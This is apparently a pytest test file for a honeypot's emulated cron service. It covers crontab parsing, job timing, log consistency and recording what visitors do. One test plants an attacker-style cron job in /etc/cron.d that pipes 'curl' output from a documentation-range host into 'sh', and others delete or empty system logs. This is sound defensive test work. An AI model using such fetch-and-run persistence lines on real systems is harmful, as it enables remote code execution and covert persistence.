"""The visitor's cron jobs run when their minute comes (honeypot/core/cron.py)."""

from datetime import datetime, timezone

import pytest

from honeypot.core import cron
from honeypot.core.identity import get_identity
from honeypot.core.modes import mode_handler
from honeypot.core.config import OperationalMode
from honeypot.core.session import session_manager
from honeypot.core.shell_state import shell_states

#: A Wednesday.
NOON = datetime(2026, 12, 30, 12, 0, tzinfo=timezone.utc)


@pytest.fixture(autouse=True)
def _active(monkeypatch):
    monkeypatch.setattr(mode_handler, "mode", OperationalMode.ACTIVE_EMULATION)


async def _run(session, line, minutes=0):
    """Run a line, with this many minutes gone by since the last."""
    shell = shell_states.get(session)
    shell.client_ip = "203.0.113.77"
    shell.machine.clock += minutes * 60
    data = {"command": line, "username": "root", "is_root": True, "pty": True, "cwd": "/root"}
    return await mode_handler.handle_interaction(session, "ssh", "command", data)


@pytest.mark.parametrize("fields, due, not_due", [
    ("* * * * *", NOON, None),
    ("*/15 * * * *", NOON.replace(minute=45), NOON.replace(minute=46)),
    ("0-10/5,30 12 * * *", NOON.replace(minute=30), NOON.replace(minute=15)),
    ("0 12 30 dec *", NOON, NOON.replace(day=29)),
    ("0 12 * * wed", NOON, NOON.replace(day=31)),
    ("0 12 * * 7", NOON.replace(day=27), NOON),
    # A date and a weekday: either will do.
    ("0 12 1 * 3", NOON, NOON.replace(day=31)),
    ("@daily", NOON.replace(hour=0), NOON),
    ("@hourly", NOON, NOON.replace(minute=1)),
])
def test_when_a_line_is_due(fields, due, not_due):
    (job,) = cron.jobs_of(f"MAILTO=''\n# comment\n{fields} /tmp/x 1\n", "root")
    assert job.due(due) and (not_due is None or not job.due(not_due))
    assert (job.user, job.command, dict(job.settings)) == ("root", "/tmp/x 1", {"MAILTO": ""})


@pytest.mark.parametrize("row", ["61 * * * * x", "* * * * x", "* * 5-2 * * x", "@sometimes x", "* * * * * ", "a b c d e f"])
def test_a_line_cron_would_not_take_is_passed_over(row):
    assert list(cron.jobs_of(row, "root")) == []


def test_percent_signs_are_input():
    (job,) = cron.jobs_of(r"* * * * * root cat > /tmp/\%x%one%two")
    assert (job.user, job.command, job.given) == ("root", "cat > /tmp/%x", "one\ntwo\n")


async def test_a_planted_job_leaves_its_traces(session):
    await _run(session, "echo '* * * * * echo $HOME $SHELL >> /tmp/out; pwd >> /tmp/out' | crontab -")
    assert "No such file" in await _run(session, "cat /tmp/out")
    shown = await _run(session, "cat /tmp/out; grep -c 'CMD (echo' /var/log/syslog; tail -1 /var/log/auth.log", minutes=2)
    assert shown.startswith("/root /bin/sh\n/root\n/root /bin/sh\n/root\n2\n")
    assert "pam_unix(cron:session): session closed for user root" in shown


async def test_what_it_fetches_is_recorded(session):
    await _run(session, "echo '*/1 * * * * root curl -s http://198.51.100.7/stage2 | sh' > /etc/cron.d/update")
    await _run(session, "id", minutes=1)
    record = await session_manager.get_session(session)
    fetched = [e for e in record.network_events if e.get("event_type") == "file_download"]
    assert [(e["url"], e["piped_to_shell"]) for e in fetched] == [("http://198.51.100.7/stage2", True)]


async def test_what_it_does_stays_apart_from_the_visitors_shell(session):
    await _run(session, "cd /opt; X=1; echo '* * * * * cd /var; X=2; touch f; exit 3' | crontab -")
    assert await _run(session, "pwd; echo $X; ls /var/f", minutes=1) == "/opt\n1\n/var/f\n"


@pytest.mark.parametrize("plant", [
    # cron passes over a table others may read, and a name with a dot.
    "echo '* * * * * touch /tmp/f' > /var/spool/cron/crontabs/root",
    "echo '* * * * * root touch /tmp/f' > /etc/cron.d/f.sh",
    "echo '* * * * * nobody-here touch /tmp/f' > /etc/cron.d/f",
    "echo '* * * * * touch /tmp/f' | crontab -; systemctl stop cron",
    "echo '* * * * * touch /tmp/f' | crontab -; crontab -r",
])
async def test_what_the_real_one_would_not_run(session, plant):
    await _run(session, plant)
    assert "No such file" in await _run(session, "ls /tmp/f", minutes=3)


async def test_a_long_absence_is_not_made_up_for_in_full(session):
    await _run(session, "echo '* * * * * echo x >> /tmp/n' | crontab -")
    await _run(session, "id", minutes=60 * 24 * 30)
    assert int(await _run(session, "wc -l < /tmp/n")) <= cron.MAX_AT_ONCE


async def test_a_job_that_never_ends_costs_little(session):
    import time

    await _run(session, "echo '* * * * * while :; do :; done' | crontab -")
    began = time.monotonic()
    await _run(session, "id", minutes=1)
    assert time.monotonic() - began < 5


async def test_the_log_covers_the_day_and_agrees_with_itself(session):
    text = await _run(session, "cat /var/log/syslog")
    hours = [row for row in text.splitlines() if "cron.hourly" in row]
    assert text.count("\n") > 8 and all(get_identity().hostname in row for row in text.splitlines())
    # The hourly jobs of the two logs have the same process ids.
    pids = {row.split("CRON[")[1].split("]")[0] for row in hours}
    auth = await _run(session, "cat /var/log/auth.log")
    assert all(f"CRON[{pid}]" in auth for pid in pids)
    assert int((await _run(session, "stat -c %s /var/log/syslog")).strip()) == len(text)


async def test_a_listing_shows_the_logs_as_they_are(session):
    said = await _run(session, "cd /var/log; stat -c '%s %n' auth.log syslog; ls -l auth.log syslog | awk '{print $5, $9}'; "
                               "ls -l | awk '$9 == \"auth.log\" || $9 == \"syslog\" {print $5, $9}'")
    rows = said.splitlines()
    assert len(rows) == 6 and rows[:2] == rows[2:4] == rows[4:]
    said = await _run(session, "cd /var/log; rm auth.log; ls | grep -c '^auth.log$'; > syslog; ls -l | awk '$9 == \"syslog\" {print $5}'")
    assert said == "0\n0\n"
